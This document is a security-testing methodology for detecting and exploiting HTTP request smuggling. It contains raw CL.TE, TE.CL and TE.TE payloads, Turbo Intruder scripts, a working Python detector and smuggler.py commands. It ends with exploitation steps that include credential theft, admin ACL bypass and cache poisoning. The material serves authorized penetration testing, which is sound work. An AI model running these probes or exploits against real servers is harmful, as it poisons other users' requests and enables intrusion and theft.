# HTTP Request Smuggling Detection Methodology

> The full detection flow from discovery to confirmation to exploitation. Confirm the smuggling type first, then choose an exploitation approach.

---

## 1. Detection decision tree

```
What protocol stack does the target use?
├─ HTTP/2 frontend + HTTP/1.1 backend → test H2.CL / H2.TE / CRLF
├─ HTTP/1.1 frontend + HTTP/1.1 backend → test CL.TE / TE.CL / TE.TE
└─ Pure HTTP/2 end-to-end → test H2.0 / H2C

Detection method selection:
├─ Timing-based → safest, does not affect other users
├─ Differential Response → more reliable, slight impact
├─ OAST (out-of-band detection) → most reliable confirmation method
└─ Automated tools → combine multiple methods
```

---

## 2. Timing-based Detection

### 2.1 CL.TE detection

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

1\r\n
A\r\n
X
```

```
Principle:
├─ If the frontend uses CL → reads 4 bytes ("1\r\nA") → forwards to the backend
├─ The backend uses TE → reads chunk "1\r\nA\r\n" → expects the next chunk
├─ The backend waits for more data → response is delayed (timeout)
└─ If the response is delayed by 5-10+ seconds → CL.TE confirmed

Control group:
├─ Normal request response time: ~100ms
├─ Probe request response time: ~5000ms+
└─ Difference > 4 seconds → highly suspected
```

### 2.2 TE.CL detection

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0\r\n
\r\n
X
```

```
Principle:
├─ If the frontend uses TE → reads until "0\r\n\r\n" → forwards
├─ The backend uses CL=6 → reads "0\r\n\r\nX" → still 1 byte short
├─ The backend waits for the remaining data → response is delayed
└─ Delay → TE.CL confirmed
```

### 2.3 Avoiding false positives

```
Causes of timing false positives:
├─ The server itself is slow (high load) → test multiple times and take the median
├─ Network latency fluctuation → compare on the same connection
├─ Backend timeout settings → different servers have different timeouts
└─ Delays caused by WAF interception

Exclusion methods:
├─ Send normal requests as a baseline and measure multiple times
├─ Ensure the delay only occurs with specific malformed requests
├─ Alternate normal/probe requests for comparison
└─ Use different CL/TE combinations to rule out a single cause
```

---

## 3. Differential Response method

### 3.1 CL.TE confirmation

```http
# Step 1: Smuggle a request prefix that will produce a 404
POST / HTTP/1.1
Host: target.com
Content-Length: 53
Transfer-Encoding: chunked

0

GET /hopefully-404-unique-path HTTP/1.1
Foo: x
```

```http
# Step 2: Immediately send a normal request
GET / HTTP/1.1
Host: target.com
```

```
Expected result:
├─ If CL.TE smuggling succeeds:
│   The response to the second normal GET / becomes 404 (poisoned by the smuggled prefix)
│   → because the backend sees: GET /hopefully-404-unique-path HTTP/1.1\r\nFoo: xGET / HTTP/1.1\r\n...
│
├─ If smuggling does not exist:
│   The first request returns 200 normally
│   The second request also returns 200 normally
│
└─ ⛔ This affects the next request → it may be another user's request being poisoned
    → Only use in authorized testing
```

### 3.2 TE.CL confirmation

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

75
GET /hopefully-404-unique-path HTTP/1.1
Host: target.com
Content-Length: 15

x=1
0

```

If the following normal request returns 404 → TE.CL confirmed.

### 3.3 Track with a unique identifier

```
⛔ Key OPSEC: use unique path names to avoid confusion
├─ GET /smuggle-test-a1b2c3d4 → unique 404 path
├─ Host: unique-id.burpcollaborator.net → OAST confirmation
└─ X-Custom: smuggle-verify-TOKEN → log tracking
```

---

## 4. Turbo Intruder automated detection

### 4.1 CL.TE auto-detection script

```python
# Turbo Intruder: detect-clte.py
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.THREADED)

    # Probe request — smuggle a prefix that will cause a 404
    probe = '''POST / HTTP/1.1\r
Host: {host}\r
Content-Length: 71\r
Transfer-Encoding: chunked\r
\r
0\r
\r
GET /smuggle-detect-{rand} HTTP/1.1\r
Host: {host}\r
X-Pad: x'''.format(host=target.baseInput.split('Host: ')[1].split('\r')[0],
                    rand='a1b2c3')

    # Normal request — check whether it is poisoned by the smuggled prefix
    normal = '''GET / HTTP/1.1\r
Host: {host}\r
\r
'''.format(host=target.baseInput.split('Host: ')[1].split('\r')[0])

    # Send the probe
    engine.queue(probe)
    import time
    time.sleep(0.5)
    # Send a normal request to check
    engine.queue(normal, gate='check')
    engine.openGate('check')

def handleResponse(req, interesting):
    if '404' in req.response:
        table.add(req)  # normal request returns 404 → smuggling confirmed
```

### 4.2 TE.CL auto-detection

```python
# Turbo Intruder: detect-tecl.py
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.THREADED)

    probe = '''POST / HTTP/1.1\r
Host: {host}\r
Content-Length: 4\r
Transfer-Encoding: chunked\r
\r
96\r
GET /smuggle-detect-te HTTP/1.1\r
Host: {host}\r
Content-Type: application/x-www-form-urlencoded\r
Content-Length: 15\r
\r
x=1\r
0\r
\r
'''.format(host=target.baseInput.split('Host: ')[1].split('\r')[0])

    engine.queue(probe)
    import time
    time.sleep(0.5)

    normal = '''GET / HTTP/1.1\r
Host: {host}\r
\r
'''.format(host=target.baseInput.split('Host: ')[1].split('\r')[0])

    engine.queue(normal, gate='check')
    engine.openGate('check')

def handleResponse(req, interesting):
    if '404' in req.response:
        table.add(req)
```

---

## 5. Burp Suite HTTP Request Smuggler extension

### 5.1 Install and use

```
Installation:
1. Burp → Extender → BApp Store
2. Search "HTTP Request Smuggler" → Install
3. Or manually download the .jar from GitHub: portswigger/http-request-smuggler

Usage:
1. Select the target request in Proxy history
2. Right-click → Extensions → HTTP Request Smuggler → Smuggle Probe
3. The extension automatically tests multiple smuggling variants:
   ├─ CL.TE
   ├─ TE.CL
   ├─ TE.TE (malformed TE header)
   ├─ H2.CL
   ├─ H2.TE
   └─ CRLF in H2 headers
4. Results appear in the Issues panel
```

### 5.2 Interpreting scan results

```
Issue types:
├─ "HTTP request smuggling, CL.TE" → CL.TE smuggling confirmed
│   Severity: High
│   Confidence: Certain (based on differential response) / Tentative (based on timing)
│
├─ "H2C smuggling" → HTTP/2 cleartext upgrade smuggling
├─ "HTTP/2 request smuggling via CRLF injection" → CRLF injection
└─ "Response queue poisoning" → response queue poisoning

⛔ Tentative results require manual verification → may be timing false positives
```

---

## 6. Automated detection script (Python raw socket)

### 6.1 CL.TE detector

```python
#!/usr/bin/env python3
"""HTTP Request Smuggling Detector — CL.TE / TE.CL"""
import socket
import ssl
import time
import sys

class SmugglingDetector:
    def __init__(self, host, port=443, use_ssl=True):
        self.host = host
        self.port = port
        self.use_ssl = use_ssl

    def _connect(self):
        sock = socket.create_connection((self.host, self.port), timeout=15)
        if self.use_ssl:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=self.host)
        return sock

    def _send_recv(self, payload, timeout=10):
        sock = self._connect()
        sock.settimeout(timeout)
        start = time.time()
        sock.sendall(payload.encode())
        try:
            response = sock.recv(65535).decode(errors='replace')
        except socket.timeout:
            response = None
        elapsed = time.time() - start
        sock.close()
        return response, elapsed

    def detect_clte_timing(self):
        """CL.TE timing detection"""
        print("[*] Testing CL.TE (timing-based)...")

        # Baseline
        normal = (
            f"POST / HTTP/1.1\r\n"
            f"Host: {self.host}\r\n"
            f"Content-Length: 5\r\n"
            f"\r\n"
            f"x=123"
        )
        _, baseline = self._send_recv(normal)
        print(f"    Baseline: {baseline:.2f}s")

        # CL.TE probe: CL=4 covers "1\r\nA", the backend waits for more chunks per TE
        probe = (
            f"POST / HTTP/1.1\r\n"
            f"Host: {self.host}\r\n"
            f"Content-Length: 4\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"1\r\n"
            f"A\r\n"
            f"X"
        )
        _, probe_time = self._send_recv(probe)
        print(f"    Probe:    {probe_time:.2f}s")

        if probe_time > baseline + 4:
            print("[!] CL.TE smuggling LIKELY DETECTED")
            return True
        else:
            print("[-] CL.TE not detected")
            return False

    def detect_tecl_timing(self):
        """TE.CL timing detection"""
        print("[*] Testing TE.CL (timing-based)...")

        # Baseline
        normal = (
            f"POST / HTTP/1.1\r\n"
            f"Host: {self.host}\r\n"
            f"Content-Length: 5\r\n"
            f"\r\n"
            f"x=123"
        )
        _, baseline = self._send_recv(normal)
        print(f"    Baseline: {baseline:.2f}s")

        # TE.CL probe: the frontend finishes reading per TE, the backend waits for more data per CL=6
        probe = (
            f"POST / HTTP/1.1\r\n"
            f"Host: {self.host}\r\n"
            f"Content-Length: 6\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"0\r\n"
            f"\r\n"
            f"X"
        )
        _, probe_time = self._send_recv(probe)
        print(f"    Probe:    {probe_time:.2f}s")

        if probe_time > baseline + 4:
            print("[!] TE.CL smuggling LIKELY DETECTED")
            return True
        else:
            print("[-] TE.CL not detected")
            return False

    def detect_tete(self):
        """TE.TE detection — test differences in handling malformed TE headers"""
        print("[*] Testing TE.TE variants...")

        te_variants = [
            "Transfer-Encoding: xchunked",
            "Transfer-Encoding : chunked",
            "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",
            "Transfer-Encoding: x\r\nTransfer-Encoding: chunked",
            "Transfer-encoding: chunked",
            "Transfer-Encoding:\tchunked",
            "Transfer-Encoding: chunked\r\n Transfer-Encoding: x",
        ]

        for variant in te_variants:
            probe = (
                f"POST / HTTP/1.1\r\n"
                f"Host: {self.host}\r\n"
                f"Content-Length: 4\r\n"
                f"{variant}\r\n"
                f"\r\n"
                f"1\r\n"
                f"A\r\n"
                f"X"
            )
            resp, elapsed = self._send_recv(probe)
            status = "TIMEOUT" if resp is None else resp.split('\r\n')[0] if resp else "EMPTY"
            flag = " ← ANOMALY" if elapsed > 5 else ""
            print(f"    [{elapsed:.1f}s] {variant.split(chr(13))[0]}: {status}{flag}")

    def run_all(self):
        print(f"=== HTTP Smuggling Detection: {self.host}:{self.port} ===\n")
        self.detect_clte_timing()
        print()
        self.detect_tecl_timing()
        print()
        self.detect_tete()

if __name__ == '__main__':
    host = sys.argv[1] if len(sys.argv) > 1 else 'target.com'
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 443
    detector = SmugglingDetector(host, port)
    detector.run_all()
```
---

## 7. The smuggler.py tool

```bash
# Install
git clone https://github.com/defparam/smuggler.git
cd smuggler

# Basic scan
python3 smuggler.py -u https://target.com

# Specify method
python3 smuggler.py -u https://target.com -m POST

# Quiet mode (only show findings)
python3 smuggler.py -u https://target.com -q

# Specify timeout
python3 smuggler.py -u https://target.com -t 10

# Output results:
# [*] Testing CL.TE... VULNERABLE
# [*] Testing TE.CL... NOT VULNERABLE
# [*] Testing TE.TE... NOT VULNERABLE
```

---

## 8. Ruling out false positives

```
Common causes of false positives and how to rule them out:
├─ 1. The server's own latency fluctuations
│   Rule out: run 5 tests in a row; only confirm if 3 or more show delay
│
├─ 2. The front end directly rejects malformed requests (400 Bad Request)
│   Rule out: a 400 response ≠ smuggling; the front end handled it correctly
│
├─ 3. WAF interception causing delay
│   Rule out: WAFs usually return characteristic responses (403 + WAF page), not timeouts
│
├─ 4. Keep-Alive timeout confusion
│   Rule out: compare behavior differences between Connection: close and keep-alive
│
├─ 5. CDN cache interference
│   Rule out: use Cache-Control: no-cache or a unique URL parameter
│
└─ 6. Backend multi-instance load balancing
    Rule out: the differential response method requires two requests to reach the same backend within a short time
    → use the same TCP connection (HTTP/1.1 keep-alive)
```

---

## 9. End-to-end flow from detection to exploitation

```
Step 1: Protocol identification
├─ curl -I https://target.com → check HTTP version
├─ Check response headers: Server, Via, X-Cache → identify proxy/CDN
└─ nmap -sV -p 80,443 target → identify web server

Step 2: Timing probing (safe phase)
├─ Send CL.TE timing probe → record delay
├─ Send TE.CL timing probe → record delay
├─ Send TE.TE variants → record anomalies
└─ Compare against baseline time → shortlist candidate types

Step 3: Differential response confirmation (low impact)
├─ Smuggle a GET /404-unique-path prefix
├─ Immediately send a normal request to check
├─ 404 response → confirm the smuggling type
└─ Repeat 2-3 times to rule out flukes

Step 4: OAST confirmation (optional, most reliable)
├─ Smuggle a request with Host: xxx.burpcollaborator.net
├─ Or smuggle a request to http://xxx.oastify.com
├─ Collaborator receives the request → 100% confirmed smuggling
└─ And the full content of the smuggled request can be confirmed

Step 5: Choose the exploitation method
├─ Steal credentials → smuggle a POST /log?stolen= prefix
├─ Bypass ACL → smuggle GET /admin
├─ Cache poisoning → smuggle a request to a static resource path + malicious Host
├─ XSS escalation → smuggle a request containing XSS
└─ SSRF → smuggle a request to an internal service

Step 6: Verify exploitation
├─ Confirm the smuggled request was processed by the backend
├─ Collect evidence (responses, screenshots, logs)
└─ Assess the scope of impact
```

---

## Reference links

- [PortSwigger - HTTP Request Smuggling](https://portswigger.net/web-security/request-smuggling)
- [defparam/smuggler - GitHub](https://github.com/defparam/smuggler)
- [Burp HTTP Request Smuggler Extension](https://github.com/PortSwigger/http-request-smuggler)
- [James Kettle - HTTP Desync Attacks (2019)](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)
